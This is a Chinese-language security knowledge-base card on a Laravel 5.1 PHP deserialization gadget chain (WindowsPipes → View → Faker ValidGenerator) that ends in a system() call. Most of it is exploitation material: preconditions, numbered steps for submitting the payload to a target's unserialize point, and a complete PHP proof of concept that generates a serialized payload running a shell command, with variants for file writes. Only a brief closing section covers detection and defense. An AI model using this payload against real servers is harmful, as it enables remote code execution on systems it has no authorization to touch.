---
id: web-php-deserialization-laravel51-windowspipes-view-validgenerator-system
title: Laravel 5.1 POP 链：WindowsPipes __destruct → View __toString → ValidGenerator __call 调 system
type: scenario
domain: web
path: web/php/deserialization
technique: laravel51-pop-chain-windowspipes-view-validgenerator-system
aliases:
- Laravel 5.1 反序列化
- WindowsPipes __destruct
- ValidGenerator __call
- DefaultGenerator __call
- Laravel POP 链 system
tags:
- php
- laravel
- deserialization
- pop-chain
- faker
- symfony
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V823
  verified_at: '2026-11-15T17:44:47+08:00'
  notes: 已对照原文全文与图01-08核对：WindowsPipes::__destruct→removeFiles→file_exists 触发 View::__toString→render→renderContents→factory->incrementRender 触发 ValidGenerator::__call、DefaultGenerator::__call 返回任意值、call_user_func(validator,res) 执行 system，与原文源码截图及 PoC（maxRetries=1、whoami/system）一致；图08 为链执行成功（弹计算器，POST 实际 default=calc.exe，文本 PoC 为 whoami，机制相同）。注意：图01 的 __destruct 代码为 events->dispatch，与 WindowsPipes 不符，属原文配图错误，链以图02 removeFiles 源码为准（作者已在 cards.json notes 标明）。未验证点：卡片 PoC 未本地复跑；frontmatter 无 sources/source_url；Laravel 5.1 为原文复现环境，非受影响区间声明，未 set affected_versions。dedup：与 ThinkPHP Windows 链、Laravel 5.4/9.18 链入口与 sink 均不同，分卡成立。
---

## 一句话结论

Laravel 5.1 反序列化可用 `Symfony\Component\Process\Pipes\WindowsPipes::__destruct → removeFiles()` 触达 `Illuminate\View\View::__toString → render() → renderContents()`，再借 `ValidGenerator::__call` 里的 `call_user_func_array([$generator, $name], $arguments)` 调 `DefaultGenerator::__call` 返回任意值，最后 `call_user_func($this->validator, $res)` 以 `validator=system` 执行命令。

## 原理

- **入口**：`WindowsPipes::__destruct()` 调用 `removeFiles()`；该方法遍历 `$this->files`，对每个元素执行 `file_exists($filename)`。若元素是对象，`file_exists` 会触发其 `__toString()`。
- **View 触发**：`Illuminate\View\View::__toString()` 调用 `render()` → `renderContents()`；`renderContents()` 先执行 `$this->factory->incrementRender()`。`$factory` 可控，设为没有 `incrementRender` 方法的对象即可触发其 `__call`。
- **ValidGenerator 中转**：`Faker\ValidGenerator::__call($name, $arguments)` 执行 `$res = call_user_func_array(array($this->generator, $name), $arguments)`；`$this->generator` 可控，设成 `Faker\DefaultGenerator` 时其 `__call` 直接 `return $this->default`，于是 `$res` 完全可控。
- **命令执行**：随后 `while (!call_user_func($this->validator, $res));`，`validator` 可控（设 `system`）、`res` 可控（设命令），即执行 `system(<命令>)`。`maxRetries` 需 ≥1，否则会在调用 validator 前抛 `OverflowException`（`$i > $this->maxRetries` 判断）。
- 整条链只依赖 Laravel 5.1 自带依赖（symfony/process、illuminate/view、faker）中的魔术方法，不需要额外 gadget。

## 触发条件

- 目标运行 Laravel 5.1，且存在 `unserialize()` 不可信输入（反序列化点、cookie/session、缓存、参数等）。
- 依赖版本与文中一致，`WindowsPipes`、`View`、`Faker\ValidGenerator/DefaultGenerator` 类可被自动加载。
- PHP 未禁用 `system` 等命令函数（或换用其他可调用函数）。

## 利用步骤

1. 本地搭建同版本 Laravel 5.1，确认上述类与方法存在。
2. 按 PoC 构造对象图：`WindowsPipes.files=[View]`，`View.factory=ValidGenerator`，`ValidGenerator.validator='system'`、`generator=DefaultGenerator(default='whoami')`、`maxRetries=1`。
3. `serialize()` 后 `urlencode`，通过目标反序列化点提交。
4. 观察命令执行（写文件/回连/弹计算器）结果。

## PoC

```php
<?php
namespace Faker;
class DefaultGenerator {
    protected $default;
    public function __construct(){ $this->default = 'whoami'; }
}
class ValidGenerator {
    protected $generator;
    protected $validator;
    protected $maxRetries;
    public function __construct(){
        $this->maxRetries = 1;
        $this->validator = 'system';
        $this->generator = new DefaultGenerator();
    }
}
namespace Illuminate\View;
use Faker\ValidGenerator;
class View {
    protected $factory;
    public function __construct(){ $this->factory = new ValidGenerator(); }
}
namespace Symfony\Component\Process\Pipes;
use Illuminate\View\View;
class WindowsPipes {
    private $files = array();
    public function __construct(){ $this->files = array(new View()); }
}
echo urlencode(serialize(new \Symfony\Component\Process\Pipes\WindowsPipes()));
```

说明：类名/属性可见性需与目标版本一致（`ValidGenerator` 属性为 protected、`WindowsPipes::$files` 为 private）；`maxRetries` 设为 1 以避免在 validator 调用前抛异常。

## 变体与关联

- 变体：把 `validator` 换成 `assert`、`call_user_func`、`file_put_contents` 等可调用函数实现写文件/其他副作用；`DefaultGenerator.default` 即传入的参数。
- 变体：同一入口链的另一个 sink 见 [[web-php-deserialization-laravel51-windowspipes-view-databasemanager-call-user-func]]；`ObjectStateToken` 入口链见 [[web-php-deserialization-laravel51-objectstatetoken-validator-evalloader-eval]]。
- 关联：[[web-php-deserialization-destruct-tostring-set-invoke-pop-system]]（PHP 魔术方法链通用构造思路）。
- 边界：目标版本/依赖不同、类不存在或 `system` 被禁用时失效；Laravel 后续版本的 gadget 已变化。

## 检测与防御

- 检测：请求中出现 `O:` 序列化对象且含 `WindowsPipes`/`ValidGenerator`/`DefaultGenerator`/`Illuminate\View\View` 类名；PHP 进程异常子进程（system 调用）。
- 防御：禁止对不可信输入 `unserialize()`，改用 JSON 等结构化格式；升级 Laravel；禁用危险函数；对反序列化数据做类白名单。
